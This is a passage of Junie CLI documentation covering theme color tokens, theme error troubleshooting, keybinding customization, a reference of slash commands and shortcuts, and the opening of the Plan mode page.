| `error` | Errors and failed steps. | `red-400` | `red-600` |
| `warning` | Warnings and states that need your attention. | `yellow-200` | `yellow-600` |
| `success` | Completed steps and successful operations. | `green-300` | `green-600` |
| `info` | Informational messages. | `blue-300` | `blue-500` |
| `text` | Main text in full-screen mode. | `gray-0` | `gray-950` |
| `textMuted` | Secondary text and shortcut descriptions. | `gray-400` | `gray-500` |
| `textSubtle` | Placeholders, metadata, and separators. | `gray-500` | `gray-400` |
| `textInverted` | Text on a colored background, such as the `/goal` status badge or the selected path in path completion. | `gray-950` | `gray-0` |
| `selectedListItemText` | The selected item in a list. | `green-300` | `green-600` |
| `shortcutHighlighted` | Keys in shortcut hints and the background of the selected file in path completion. | `indigo-300` | `indigo-500` |
| `background` | Application background in full-screen mode. | `gray-900` | `gray-50` |
| `backgroundPanel` | Popups and side panels. | `gray-925` | `gray-0` |
| `backgroundElement` | The prompt input and notification cards. | `gray-800` | `gray-100` |
| `border` | Frames, dividers, and table borders. | `gray-500` | `gray-400` |
| `borderActive` | Reserved. | `gray-850` | `gray-200` |
| `borderSubtle` | Reserved. | `gray-700` | `gray-150` |
| `textSelectionBackground` | Background of text selected with the mouse. | `blue-800` | `blue-200` |
| `cursorBackground` | The prompt caret. | `green-300` | `green-600` |
| `cursorForeground` | The character under the prompt caret. | `gray-950` | `gray-0` |
| `badgeBackground` | Background of promotion badges in the model list. | `red-400` | `red-600` |
| `badgeForeground` | Text of promotion badges in the model list. | `gray-0` | `gray-0` |
| `activeTabBackground` | Background of the active tab. | `indigo-300` | `indigo-500` |
| `activeTabForeground` | Text of the active tab. | `gray-0` | `gray-0` |
| `inputModePlan` | The prompt marker and caret in Plan mode. | `yellow-200` | `yellow-600` |
| `inputModeDebug` | The prompt marker and caret in Debug mode. | `indigo-300` | `indigo-500` |
| `inputModeBash` | The prompt marker and caret in Bash mode. | `blue-300` | `blue-500` |
| `inputModePlaybook` | The prompt marker and caret in Playbook mode. | `purple-300` | `purple-600` |
| `categorical1` | Colors used to distinguish subagent names, usage chart series, and effort and default preset levels. | `blue-300` | `blue-500` |
| `categorical2` | See `categorical1`. | `green-300` | `green-600` |
| `categorical3` | See `categorical1`. | `yellow-200` | `yellow-600` |
| `categorical4` | See `categorical1`. | `indigo-300` | `indigo-500` |
| `categorical5` | See `categorical1`. | `purple-300` | `purple-600` |
{width="800"}

### Diffs

| Token | Used for | `dark` | `light` |
|-------|--------|--------|---------|
| `diffHighlightAdded` | The `+` marker on an added line. | `gray-500` | `gray-400` |
| `diffHighlightRemoved` | The `-` marker on a removed line. | `gray-500` | `gray-400` |
| `diffAddedBg` | Background of an added line. | `green-900` | `green-100` |
| `diffRemovedBg` | Background of a removed line. | `red-900` | `red-100` |
| `diffAddedWordBg` | Background of changed words in an added line. | `#71A081` | `#B2FFB2` |
| `diffRemovedWordBg` | Background of changed words in a removed line. | `#C08888` | `#FFAAAA` |
| `diffContextBg` | Reserved. | `gray-900` | `gray-50` |
| `diffLineNumber` | Line numbers. | `gray-500` | `gray-400` |
| `diffHunkHeader` | The `@@` header at the start of a diff hunk. | `gray-500` | `gray-400` |
{width="800"}

### Markdown

| Token | Used for | `dark` | `light` |
|-------|--------|--------|---------|
| `markdownText` | Parts of highlighted code blocks that have no syntax color. | `gray-0` | `gray-950` |
| `markdownHeading` | Headings. | `purple-300` | `purple-600` |
| `markdownLink` | Link URLs displayed next to the link text when the terminal does not support hyperlinks. | `blue-300` | `blue-500` |
| `markdownLinkText` | Link text. | `blue-300` | `blue-500` |
| `markdownCode` | Inline code. | `gray-400` | `gray-500` |
| `markdownBlockQuote` | Reserved. | `gray-400` | `gray-500` |
| `markdownEmph` | Reserved. | `gray-0` | `gray-950` |
| `markdownStrong` | Reserved. | `gray-0` | `gray-950` |
| `markdownHorizontalRule` | Reserved. | `gray-500` | `gray-400` |
| `markdownListItem` | Unordered list markers. | `gray-500` | `gray-400` |
| `markdownListEnumeration` | Ordered list numbers. | `gray-500` | `gray-400` |
| `markdownCodeBlock` | Code blocks without syntax highlighting. | `gray-400` | `gray-500` |
{width="800"}

### Syntax highlighting

Junie CLI highlights code blocks and file diffs written in Kotlin, Java, Python, JavaScript, TypeScript, JSON, YAML, XML, HTML, CSS, and shell scripts. Code in other languages keeps the `markdownCodeBlock` color in code blocks and the default text color in diffs. References to variables and members, such as `items.size()`, are not colored.

| Token | Used for | `dark` | `light` |
|-------|--------|--------|---------|
| `syntaxKeyword` | Keywords, modifiers, and literals such as `true` and `null`. | `gray-0` | `gray-950` |
| `syntaxFunction` | Function names in declarations and in calls without a receiver, shell commands, and CSS functions. | `yellow-200` | `yellow-600` |
| `syntaxVariable` | Declared variable and parameter names, JSON and YAML keys, markup attributes, CSS properties, and shell variables. | `blue-300` | `blue-500` |
| `syntaxString` | Strings and markup attribute values. | `green-300` | `green-600` |
| `syntaxNumber` | Numbers, and CSS colors and lengths. | `green-300` | `green-600` |
| `syntaxType` | Class and type names, markup tag names, CSS selectors, and YAML anchors. | `gray-0` | `gray-950` |
| `syntaxOperator` | Operators. | `gray-0` | `gray-950` |
| `syntaxComment` | Comments and docstrings. | `gray-500` | `gray-400` |
| `syntaxPunctuation` | Brackets, separators, and other punctuation. | `gray-500` | `gray-950` |
{width="800"}

Reserved tokens are accepted in theme files but do not affect the current interface.

## Troubleshoot theme errors

Junie CLI validates theme files at startup. If a file contains errors, the theme is not added to the list. The home screen shows the total number of errors. Run `/themes` to see the errors grouped by file above the theme list:

An example of possible theme issues:

```text
⚠ 2 Issues in nord.json
  theme.primary: "nord8" is neither a def nor a palette color
  defs.frost: invalid color "#88C0D", expected #RRGGBB
```

The path before each error message identifies the JSON key to fix. Correct the file and restart Junie CLI to load it again.

If Junie CLI cannot load your selected theme or the selected theme file is missing, it falls back to **Auto**. Your theme selection remains saved in settings until you select a theme, including **Auto**. Once the file is fixed or restored, restart Junie CLI to apply the theme again.

#### Customize keyboard shortcuts

# Customize keyboard shortcuts

<primary-label ref="eap"/>
<show-structure for="chapter" depth="2" />

> This feature is currently in the [Early Access Program](Junie-CLI-EAP.md). To try it,
> [install the Early Access version](Junie-CLI-EAP.md#install-eap) of Junie CLI.

Run `/settings` and select **Edit Keymap** to change shortcuts. To edit shortcuts in JSON, use personal overrides for changes that apply to every keymap, or create a preset you can select in `/settings`. For editor controls, see [Keymap and shortcuts](Junie-CLI-configuration.md#keymap-and-shortcuts).

## Personal overrides

Create or edit `keybindings.json` in Junie Home (`~/.junie` by default, or [`$JUNIE_HOME`](Environment-variables.md) if set). This example adds `F8` as the first shortcut for opening the transcript:

```json
{
  "shortcuts": {
    "chat": {
      "showTranscript": { "prepend": ["f8"] }
    }
  }
}
```

Junie CLI reloads the file when you save it. You don't need to restart.

## Reusable presets

1. Create a `keybindings` directory in Junie Home.
2. Save the example below as `keybindings/my-keys.json`.
3. Restart Junie CLI. Run `/settings` and select **My keys** under **Keymap**.

This preset inherits **Auto** and adds `F9` as the first shortcut for opening the transcript:

```json
{
  "title": "My keys",
  "extends": "auto",
  "shortcuts": {
    "chat": {
      "showTranscript": { "prepend": ["f9"] }
    }
  }
}
```

Restart Junie CLI after changing a preset file. Personal overrides apply on top of the selected preset, so if you use both examples, `F8` takes priority over `F9`. See [Keymap selection and Auto mode](Junie-CLI-configuration.md#keymap-selection-and-auto-mode) for how Junie CLI selects and combines keymaps.

## Binding syntax

Under `shortcuts`, group action IDs by context. For each action, use one of the following forms:

- **Replace**: use a shortcut string such as `"alt+enter"` or an array in priority order such as `["alt+p", "ctrl+m"]`. Use `[]` to clear the action's shortcuts.
- **Patch**: use an object with `prepend`, `append`, or `remove` to change inherited bindings without replacing the whole list.

Use a top-level `"unbind": ["ctrl+b"]` to free a shortcut across all contexts before applying that file's `shortcuts`. See [syntax, conflicts, and validation](Junie-CLI-configuration.md#syntax-conflicts-and-validation) for shortcut notation and required bindings.

#### Reference

# Reference

Complete reference for the slash commands (`/`) and shortcuts available in Junie CLI (interactive mode).

## Built-in slash commands

> Commands shown with `<...>` accept optional raw trailing text: Junie CLI passes everything after the command token 
> as one argument. 
> 
> For example, `/new fix failing tests` opens another live session with `fix failing tests` in the prompt. `/plan refactor commands`
> enables plan mode and submits `refactor commands` immediately. 
> 
> Commands without `<...>` do not accept arguments unless an optional argument is documented below.

{id="optional-text-as-arguments"}

| Command                  | Description                                                                                                                                                                                                                                                                                                                                                      |
|--------------------------|------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `/account`               | Manage your Junie Accounts and Junie API keys, or connect your own API key from Anthropic, OpenAI, and other OpenAI API-compatible providers.                                                                                                                                                                                                                    | 
| `/branch [name]`         | Copy the current conversation into a new session and switch to it. If you provide `[name]`, Junie uses it as the title of the new session.                                                                                                                                                                                                                       |
| `/brave`                 | Cycle through the [brave mode](Junie-CLI.md#brave-mode) levels (Off, Auto, On) that control how much Junie CLI relies on user approval before running potentially sensitive actions.                                                                                                                                                                              |
| `/commands`              | List custom slash commands (and in the interactive TUI, create/manage them). In ACP clients, `/commands` prints a Markdown listing with sources and edit paths; create/edit still happens via Markdown files or the TUI.                                                                                                                                          |
| `/context`               | Inspect context usage for the last measured main-agent request, including estimated categories and free space. In the interactive terminal, opens the same read-only report as the clickable context indicator. In ACP clients, returns the report as Markdown. This is not accumulated usage or a prediction of the next request. |
| `/copy [N]`              | Copy an assistant response to the clipboard. Without `[N]`, copies the most recent response. With `[N]`, copies the Nth-latest response (`1` = most recent, `2` = the one before that, and so on).                                                                                                                                                              |
| `/debug`                 | Toggle [debug mode](Junie-CLI-Debug-Mode.md), in which Junie CLI acts as an AI debugging assistant against a live debugger session in a connected JetBrains IDE. Fixed shortcut: `Shift+Tab` cycles through default, Plan, and Debug mode when available. |
| `/demo`                  | Launch a [visual demo](Junie-CLI-demo.md) of a feature inside a disposable VM. Junie asks [what to demo](Junie-CLI-demo.md#choosing-what-to-demo) and offers scopes based on the state of your repository: the changes of the current branch, uncommitted changes, the last commit, the changes of the current session, a smoke test, or a request you [describe yourself](Junie-CLI-demo.md#describing-the-demo-yourself). |
| `/effort`                | Set the reasoning [effort level](Junie-CLI.md#model-and-effort) for the current model. The set of supported effort levels depends on the selected model.                                                                                                                                                                                                         |
| `/extensions <arg>`      | Browse, install, update, and manage [Junie CLI extensions](Junie-CLI-Extensions.md) — bundles of agent skills, MCP servers, subagents, custom commands, and guidelines. In ACP, opens an Agent UI dashboard when supported; otherwise it shows a Markdown overview and uses elicitation forms when available. Explicit subcommands such as `/extensions install` are also supported. |
| `/feedback <prompt>`     | Share feedback about the current session with the Junie team. If you provide `<prompt>`, Junie opens the feedback screen with that text as an editable draft. <tip>A ZIP file with the current session logs is automatically attached to the submitted feedback response. </tip>                                                                                 |
| `/history [sessionId]`   | Open Task history to search sessions, inspect task counts and disk usage, delete saved sessions (`Ctrl+X` / `Delete`), switch between live sessions, or resume a saved session from a previous run. Press `Tab` or `Shift+Tab` to switch between **Current project** and **All sessions**. If you provide `[sessionId]`, Junie resumes or switches directly to that session - handy with the `/branch` flow. |
| `/ide`                   | Show the current JetBrains IDE connection status and the JetBrains IDE features available to the current session. For details, see [Junie CLI and JetBrains IDE integration](Junie-CLI-JetBrains-IDE-integration.md).                                                                                                                                            |
| `/install-github-action` | Launch an interactive wizard for installing and configuring [Junie GitHub Action](Junie-on-GitHub.md) in the current GitHub repository.                                                                                                                                                                                                                          |
| `/import`                | Import user- or project-level configs from other coding agents. <br><br>Junie CLI detects and suggests import of guidelines, agent skills, slash commands, or MCP server configurations from other coding agents like Claude Code, Codex, or Cursor.                                                                                                             |
| `/local`                 | Set up [Junie Local](Junie-Local.md), a local inference engine that runs a large coding model on your own machine. Opens the setup screen to install a model, or the list of installed models when at least one is installed. In ACP, clients with Agent UI see an interactive local-model view; other clients keep the existing elicitation fallback.                                           |
| `/mcp`                   | List and manage MCP servers. In interactive Junie CLI, opens the management screen. In ACP, lists Junie-only local servers with runtime status and client-provided session servers. Use `/mcp <server>` in ACP to inspect one server's tools (quote `/mcp "authorize"` if a server is named `authorize`), or `/mcp authorize [<server>]` while idle to run browser OAuth for servers with **Authorization required** status. Neither `/mcp` nor `/mcp <server>` edits the configuration. See [Configure shared MCP servers in JetBrains Air](Junie-CLI-MCP-configuration.md#configure-shared-mcp-servers-in-jetbrains-air) and [OAuth authorization](Junie-CLI-MCP-configuration.md#oauth-authorization). |
| `/model`                 | Select the main Large Language Model (LLM) to be used by Junie CLI and, for supported models, the reasoning [effort level](Junie-CLI.md#model-and-effort). <br><br>`Default` is the recommended pre-selected option with the best price quality ratio. The model behind the `Default` option is set dynamically and may change as new models are released. <br><br>With more than one model provider, such as JetBrains AI, Junie Local, or a BYOK provider, the models are split into one tab per provider. Press <shortcut>Tab</shortcut> or <shortcut>Shift+Tab</shortcut> to switch tabs. |
| `/new <prompt>`          | Start another live session. If you provide `<prompt>`, Junie opens the session with that text in the prompt.                                                                                                                                                                                                                                                    |
| `/plan <prompt>`         | Toggle [plan mode](Junie-CLI-Plan-Mode.md). If you provide `<prompt>`, Junie enables plan mode and submits the prompt immediately.                                                                                                                                                                                                                               |
| `/remote`                | Open the current Junie CLI session in a web browser. For details, see [Remote Mode](Junie-CLI-Remote-Mode.md).                                                                                                                                                                                                                                                   |
| `/review [target]`       | Start a [local code review](Junie-CLI.md#local-code-review) of your changes before you commit them. Without an argument, pick a review target in the wizard or type your own in its text field. Otherwise Junie works out the target from your text: a commit, a branch to compare against, a revision range, a number of recent commits, your staged or unstaged changes, or plain review instructions. Requires a git repository. |
| `/revert`                | Open revert history. Press `Enter` to apply the selected revert, including subsequent changes. Press `p` to preview its diff without applying it. In the preview, `p` or `Esc` returns to history with the selection preserved; `Enter` does not apply changes. |
| `/sandbox`               | Toggle [sandbox mode](Junie-CLI.md#sandbox-mode), currently in the [EAP](Junie-CLI-EAP.md), on macOS and Linux in the TUI and ACP. It is not available on Windows. ACP alone also accepts `/sandbox on` and `/sandbox off`. CLI `--sandbox` locks the toggle; the command reports the override. Activation validates the runtime and policy; failure leaves the mode off and allows retry after repair. You can always turn sandbox mode off, even if the runtime is broken. Packaged macOS and Linux builds include a compatible `srt`; Linux also requires system dependencies. Agent terminal commands and native edits have restricted filesystem access; network access is unrestricted by default. You can explicitly ask the agent to change `~/.junie/sandbox.json` through a native edit tool, but each change requires fresh human approval. In the TUI, enabling sandbox mode switches to your sandboxed brave-mode preference (`On` by default), and the command also reports recorded denials for the session. |
| `/settings`              | Change Junie CLI settings, including theme, notifications, step limit, subagents mode, and diff view mode. |
| `/themes`                | Choose the color theme from the built-in themes and your [custom themes](Junie-CLI-themes.md). Problems found in theme files are listed above the themes. Alias: `/theme`. |
| `/quit`                  | Exit Junie CLI interactive mode while staying logged in.                                                                                                                                                                                                                                                                                                         |
| `/restart`               | Restart Junie CLI and reopen the current session, applying an already downloaded update. Requires the managed launcher (`junie` shim).                                                                                                                                                                                                                                   |
| `/teleport [path]`       | Pack the current session into a zip archive so it can be continued on another machine. Without `[path]`, Junie writes `teleport-<sessionId>.zip` to the `teleport` folder of the Junie home (`~/.junie/teleport/` by default). If `[path]` is a directory, the archive is written there; otherwise `[path]` is the archive file. Junie prints the full archive path and the steps to run on the other machine. Stop any running task first. The archive contains the conversation and terminal output. |
| `/continue [archive]`    | Restore a session packed by `/teleport` into the current project. Copy the zip from the other machine into the `teleport` folder of the Junie home (`~/.junie/teleport/` by default). Without `[archive]`, Junie lists the archives in that folder. `[archive]` can be a file name from that folder or a path to the zip anywhere else. If that session already exists here, the TUI asks before replacing it; in ACP, run `/continue <archive> replace`. The previous copy is kept next to it. The project must be a clean checkout of the same repository when the archive carries code. In ACP, open the restored session from the session list. |
| `/title [name]`          | Set the title of the current session. If you provide `[name]`, Junie uses it as the session title. If you omit it, Junie auto-generates a title by summarizing the whole conversation. A title you set this way persists across session reloads and is shown in `/history`, the terminal window title, and task-completion notifications, and it is not overwritten by the agent's automatic name. Alias: `/rename`. |
| `/update`                | Check for updates and install if available. After download, run `/restart` to apply.                                                                                                                                                                                                                                                                             |
| `/stats`                | Show usage statistics for the current session and all-time totals, including token usage, costs, and models used by the main agent and subagents, code changes, and (on JetBrains AI) your remaining balance. Aliases: `/usage`, `/cost`, `/quota`, `/balance`, `/credits`. |
| `/worktree`              | Open the worktree menu to create or switch to an isolated Git worktree for parallel file changes. See [Parallel sessions and worktrees](Junie-CLI-Worktrees.md).                                                                                                                                                                                                  |
| `/agent-mode`            | Choose the session mode: `Classic` or `Chat`. The mode is locked after the first prompt of a session.                                                                                                                                                                                                                                                            |
| `/compress`              | Compress the conversation context before the next task, which may discard some information. Alias: `/compact`.                                                                                                                                                                                                                                                   |
| `/goal [message]`        | Run the task in orchestrated, step-by-step mode (Junie auto-plans if needed). Use `/goal stop` to leave orchestrated mode. If you provide `[message]`, Junie starts working on it. Not available with Junie Lite: `/goal` explains that and asks you to switch model. `/goal stop` keeps working.                                                                     |
| `/link`                  | Show and copy the current session's `junie://sessions/<id>` link. Pass the link back to the CLI to resume the session: `junie junie://sessions/<id>`. Interactive TUI only; the link references a local session in the same Junie Home. No data is uploaded.                                                                                                      |
| `/logs`                  | Export the current session logs as a ZIP archive for bug reports. Alias: `/export-logs`.                                                                                                                                                                                                                                                                         |
| `/project-onboarding`    | Analyze your project and suggest improvements that help the agent work more effectively.                                                                                                                                                                                                                                                                         |
| `/promo`                 | Activate a promo code for trial tokens.                                                                                                                                                                                                                                                                                                                          |
| `/pull-request [pr]`     | Review a pull request or merge request in the [EAP](Junie-CLI-EAP.md). If you provide `[pr]`, Junie CLI reviews that pull request. Alias: `/pr`. |
| `/skills`                | List the agent skills available in the current session.                                                                                                                                                                                                                                                                                                          |
| `/voice`                 | Record voice input from your microphone. Aliases: `/mic`, `/record`.                                                                                                                                                                                                                                                                                             |
{width="800"}

You can also add your own slash commands to Junie CLI. For details, see [Custom slash commands](Custom-slash-commands.md).

ACP V2 clients receive the supported command list when a session starts and when skills, custom commands, or model-dependent availability change.
They can run `/plan`, `/skills`, `/commands`, `/import`, `/review`, `/title`, `/teleport`, `/continue`, `/feedback`, `/compress`, enabled skills, custom commands,
and available `/stats`, `/context`, and `/logs` commands. `/compact` is an alias of `/compress`. ACP V1 and V2 advertise `/local` only when the platform supports local models
and the client supports form elicitation; installation runs in the current turn with progress updates. In ACP V2, bare `/plan` selects Plan mode for the next prompt.
`/plan <prompt>` selects Plan mode and submits the prompt immediately. Repeated commands keep Plan selected.
In ACP, `/plan close` returns to Default and clears all session planning, including Goal planning and open reviews, without deleting the plan file. It also stops a running Goal, not only Goal planning. The next agent submission uses Default routing unless another mode is selected first.
Selecting `stop` in a standalone or Goal-owned Plan review uses the same cleanup. It clears active planning and the client plan presentation, returns to Default, and keeps the saved plan file.
An unchanged closed plan stays inactive. Bare `/plan` or client Plan-mode selection explicitly restores it. `/plan <prompt>` starts with clean PlanState. In Classic sessions, it creates a new plan file without reusing the closed file.
Fresh-file isolation is not guaranteed for resumed Chat sessions. These commands do not reset their retained plan context, so a later save can reuse the closed file.
`close` is case-insensitive and must be the only argument. `/plan close the auth bug` still submits a planning task.
Turn completion and cancellation do not reset Plan. Client selection and explicit review decisions can exit it.

ACP V2 offers `/goal` only to clients with form support and a compatible model.
Bare `/goal` selects Goal for the next prompt. `/goal <objective>` selects Goal and requests setup before dispatch.
ACP uses `/goal close` for an explicit exit. Interactive setup can enter Goal-owned Plan and return to Goal after review.
Resume and supported model changes preserve valid Goal context and budget. An incompatible model closes Goal with an explicit message.
ACP V2 does not advertise TUI commands such as `/ide` and `/remote`.

## Keymap and shortcuts

The shortcut tables below list **built-in defaults**. Junie CLI adapts them to your operating system, terminal, and keyboard protocol. Open help with `?` to see the shortcuts available in your current session.

Keymap selection and editing in `/settings` are available in Early Access. See [Customize keyboard shortcuts](Junie-CLI-keybindings.md) for instructions.

## Configurable actions

In Early Access, use the context keys and action names below under `shortcuts` in `~/.junie/keybindings.json` or custom presets in `~/.junie/keybindings/*.json`.

| Context | Action and name | Default shortcut | Description |
|---|---|---|---|
| `global` | Quit / interrupt<br>`quit` | `Ctrl+C` | Cancel running task or press twice to quit (cannot be unbound). |
| `global` | Toggle focus<br>`toggleFocus` | `Ctrl+G` | Toggle focus where supported. |
| `global` | Copy selection<br>`copySelection` | `Ctrl+Shift+C`, `Cmd+C`, `Ctrl+Insert` | Copy the active fullscreen text selection without clearing it. |
| `selection` | Copy selection<br>`copySelection` | `Ctrl+C` | Copy and clear the active fullscreen text selection (active only while text is selected). |
| `chat` | Open full session log<br>`showTranscript` | `Ctrl+O` (`Alt+O` fallback in JetBrains IDE on Windows/Linux/WSL) | Open or close the session transcript, or open the selected subagent's transcript. |
| `chat` | Open plan<br>`showPlan` | `Ctrl+P` | Switch between the task and its plan when a plan is available. |
| `chat` | Search prompts<br>`searchPrompts` | `Ctrl+R` (`Alt+R` fallback in JetBrains IDE on Windows/Linux/WSL) | Search previous prompts from the main prompt. |
| `chat` | Open subagent tasks<br>`showSubagents` | `Ctrl+T` (`Alt+T` fallback in JetBrains IDE on Windows/Linux/WSL) | Open the subagent view when the session has subagents. |
| `chat` | Toggle notifications<br>`toggleNotifications` | `Ctrl+N` (`Alt+N` primary in JetBrains IDE on Windows/Linux/WSL) | Open or close notifications in the fullscreen task view. |
| `chat` | Cycle Brave mode<br>`cycleBraveMode` | `Ctrl+B` (`Ctrl+Shift+B` / `Alt+B` in `tmux` and `zellij`) | Cycle [brave mode](Junie-CLI.md#brave-mode) from the prompt or goal setup when configuration allows it. |
| `chat` | Toggle sandbox mode<br>`toggleSandboxMode` | `Ctrl+]` | Run the `/sandbox` workflow from the prompt ([EAP](Junie-CLI-EAP.md), macOS and Linux only). |
| `chat` | Toggle Plan mode<br>`togglePlanMode` | `Shift+Tab` | Cycle default, Plan, and available Debug modes in the prompt. |
| `chat` | Change model<br>`chooseModel` | `Ctrl+M` (Kitty), `Alt+P` | Open the `/model` picker while typing a prompt. |
| `chat` | Cycle reasoning effort<br>`cycleEffort` | `Alt+E` | Cycle reasoning effort level for the current model when editable. |
| `chat` | Change reasoning effort<br>`chooseEffort` | `Ctrl+Shift+E` (Kitty) | Open the `/effort` picker while preserving the current prompt draft. |
| `chat` | Cancel running task<br>`cancel` | `Esc` (`Ctrl+X` fallback in JetBrains IDE) | Cancel the running task or active chat prompt action (modal dismissal always accepts `Esc`). |
| `input` | Insert newline<br>`newline` | `Shift+Enter`, `Ctrl+J`, `Alt+Enter` | Insert a newline in the prompt. |
| `input` | Submit prompt<br>`submit` | `Enter`, `Ctrl+Enter` | Submit the current prompt (cannot be unbound). |
| `input` | Move cursor left<br>`cursorLeft` | `Left` | Move the prompt cursor one character left. |
| `input` | Move cursor right<br>`cursorRight` | `Right` | Move the prompt cursor one character right. |
| `input` | Move cursor up<br>`cursorUp` | `Up` | Move the prompt cursor up or navigate prompt history/suggestions. |
| `input` | Move cursor down<br>`cursorDown` | `Down` | Move the prompt cursor down or navigate prompt history/suggestions. |
| `input` | Move to line start<br>`lineStart` | `Home`, `Ctrl+A` (`Cmd+Left` on macOS Kitty) | Move the cursor to line start. |
| `input` | Move to line end<br>`lineEnd` | `End`, `Ctrl+E` (`Cmd+Right` on macOS Kitty) | Move the cursor to line end. |
| `input` | Move to prompt start<br>`promptStart` | `Ctrl+Home` | Move the cursor to the start of the whole prompt. |
| `input` | Move to prompt end<br>`promptEnd` | `Ctrl+End` | Move the cursor to the end of the whole prompt. |
| `input` | Move word backward<br>`wordBackward` | `Ctrl+Left`, `Alt+Left`, `Alt+B` | Move cursor one word backward. |
| `input` | Move word forward<br>`wordForward` | `Ctrl+Right`, `Alt+Right`, `Alt+F` | Move cursor one word forward. |
| `input` | Delete line<br>`deleteLineBackward` | `Ctrl+U` (`Cmd+Backspace` on macOS Kitty) | Delete from the cursor to the start of the line. |
| `input` | Delete to line end<br>`deleteLineForward` | `Ctrl+K` | Delete from the cursor to the end of the current line. |
| `input` | Delete character forward<br>`deleteCharForward` | `Delete` (`Ctrl+D` in `emacs`) | Delete the character after the cursor. |
| `input` | Delete word backward<br>`deleteWordBackward` | `Ctrl+Backspace`, `Alt+Backspace` | Delete the word before the cursor using punctuation-aware word boundaries. |
| `input` | Delete word (whitespace)<br>`deleteUnixWordBackward` | `Ctrl+W` | Delete the whitespace-delimited word before the cursor (`unix-word-rubout`). |
| `input` | Delete word forward<br>`deleteWordForward` | `Ctrl+Delete`, `Alt+Delete`, `Alt+D` | Delete the word after the cursor using punctuation-aware word boundaries. |
| `input` | Yank last killed text<br>`yank` | `Ctrl+Y` | Insert text deleted by the last word or line kill. Yank does not restore pasted blocks shown as placeholders. To recover a removed block, undo the deletion. |
| `input` | Undo<br>`undo` | `Ctrl+Z` (Kitty), `Ctrl+_`, `Cmd+Z` | Undo an edit in the prompt. |
| `input` | Paste image<br>`pasteImage` | `Ctrl+V`, `Cmd+V` (`Alt+V` on Windows/WSL/JetBrains IDE) | Paste an image from the clipboard. |
| `scroll` | Scroll page up<br>`pageUp` | `PageUp`, `Shift+PageUp` | Scroll the fullscreen viewport up by one page. |
| `scroll` | Scroll page down<br>`pageDown` | `PageDown`, `Shift+PageDown` | Scroll the fullscreen viewport down by one page. |
| `scroll` | Scroll to top<br>`top` | `Shift+Home` | Jump to the top of the fullscreen viewport. |
| `scroll` | Scroll to bottom<br>`bottom` | `Shift+End` | Jump to the bottom of the fullscreen viewport and resume following output. |
| `scroll` | Previous user message<br>`prevMessage` | `Alt+PageUp`, `Ctrl+PageUp` | Jump up to the previous sent user prompt in the fullscreen viewport. |
| `scroll` | Next user message<br>`nextMessage` | `Alt+PageDown`, `Ctrl+PageDown` | Jump down to the next sent user prompt (or resume following output at the bottom). |
{width="800"}

Revert preview uses fixed `p`, not `chat.showPlan`. Remapping or clearing `chat.showPlan` does not affect it.

## Navigation

Structural UI controls are fixed and cannot be customized.
Screen-local `Ctrl+A`, `Ctrl+F`, `Ctrl+L`, `Ctrl+S`, and `Ctrl+X` controls also remain fixed.
For example, `Ctrl+L` starts a session from the main prompt, with confirmation when needed, but is unavailable in thread replies.
In the model picker, `Ctrl+L` starts local model setup when offered. Screen hints identify the applicable action.
In session history, `Ctrl+X` deletes the selected session.

| Shortcut       | Description                                                             |
|----------------|-------------------------------------------------------------------------|
| `Ctrl+C` twice | Quit Junie CLI interactive mode.                                        |
| `!`            | Run a shell command in the embedded terminal. Example: `!ls`.           |
| `@`            | Search for a file or folder in your project to attach it to the prompt. |
| `/`            | Open the slash command suggestion menu.                                 |
| `?`            | Open the help menu to see effective shortcuts for available actions.    |
| Arrow keys | Navigate active lists/menus (prompt cursor arrows are configurable under `Input`). |
| `Tab` / `Shift+Tab` | Traverse focus or switch tabs where offered. In the prompt, `Shift+Tab` cycles default, Plan, and available Debug modes; an active goal locks the mode. |
| `Esc` | Cancel or return from the current view without confirming its action. |
| `Ctrl+1`–`Ctrl+9` / `Ctrl+0` | Activate positional numbered choices where offered. |
| `Enter` in revert history | Apply the selected cumulative revert. An empty history does nothing. |
| `p` in revert history | Preview the selected diff without applying changes. An empty history does nothing. |
| `p` / `Esc` in revert preview | Return to history with the selection preserved. `Enter` in the preview never applies a revert. |
| `Ctrl+S` | Scroll to the bottom of the conversation. |
| `Ctrl+M` | Open the `/model` selection while typing a prompt. The prompt text is kept. Available only in terminals that support the Kitty keyboard protocol, such as Ghostty, kitty, or WezTerm. In other terminals, `Ctrl+M` works as `Enter` and submits the prompt. |
{width="706"}

## Text editing

Most prompt editing and cursor movement shortcuts are configurable through the `input` bindings above. Character-level `Backspace` and `Delete` remain fixed.
With an active goal in the main prompt, `Ctrl+E` opens the goal-limit editor only while it is bound to `input.lineEnd`. With the default keymap, `End` still moves the cursor to the end of the line.

| Shortcut                    | Description                           |
|-----------------------------|---------------------------------------|
| `Shift+Enter` / `Alt+Enter` / `Ctrl+J` | Insert a new line in the prompt. |
| `Home` / `Cmd+Left` | Move the cursor to line start. |
| `Ctrl+E` / `End` / `Cmd+Right` | Move the cursor to line end, except for `Ctrl+E` with an active goal as described above. |
| `Alt+B`                     | Move cursor one word backward.        |
| `Alt+F`                     | Move cursor one word forward.         |
| `Ctrl+U`                    | Delete from the cursor to the start of the displayed line. |
| `Ctrl+W`                    | Delete the word before the cursor.    |
| `Backspace` / `Delete` | Delete the character before/after the cursor. |
| `Ctrl+Z` / `Cmd+Z` | Undo an edit. |
| `Ctrl+V` / `Cmd+V` | Paste. Fixed aliases also include `Shift+Cmd+V`, `Ctrl+Cmd+V`, and `Ctrl+Shift+Cmd+V`. |
{width="706"}

`Cmd` names the Super modifier on macOS, not Meta. The terminal must report each combination distinctly;
these defaults are not a guarantee of physical-key support in every terminal.

#### Plan mode

# Plan mode

<show-structure for="chapter" depth="3" />

<tldr>
  Shortcut to enter Plan mode: <code>Shift+Tab</code>
</tldr>

In Plan mode, Junie CLI analyzes the codebase with read-only operations and produces a design document for the task
before any code is written. You can review the plan, push back on assumptions, and adjust the scope — and only then
let Junie CLI implement it.

## How Plan mode works

When Plan mode is enabled, Junie CLI focuses on understanding the task and shaping a concrete implementation plan rather
than modifying the project:

- Junie CLI uses read-only operations to explore the codebase, configuration, and any context attached to the prompt.
- Instead of editing files, Junie CLI produces a plan that captures the scope, key decisions, and the reasoning behind
  them.
- The plan is treated as a living design document: when requirements change in the same session, the plan is
  updated alongside them.
- Once the plan is confirmed, Junie switches to implementation and applies the changes described in the plan.

Plan mode is most useful for non-trivial tasks where alignment on intent and approach matters more than producing
code as fast as possible.

## Enable Plan mode

You can enable Plan mode in the following ways:

- Press `Shift+Tab` in the prompt area to cycle through the default mode, Plan mode, and Debug mode (Debug mode
  appears in the cycle only when it is available).
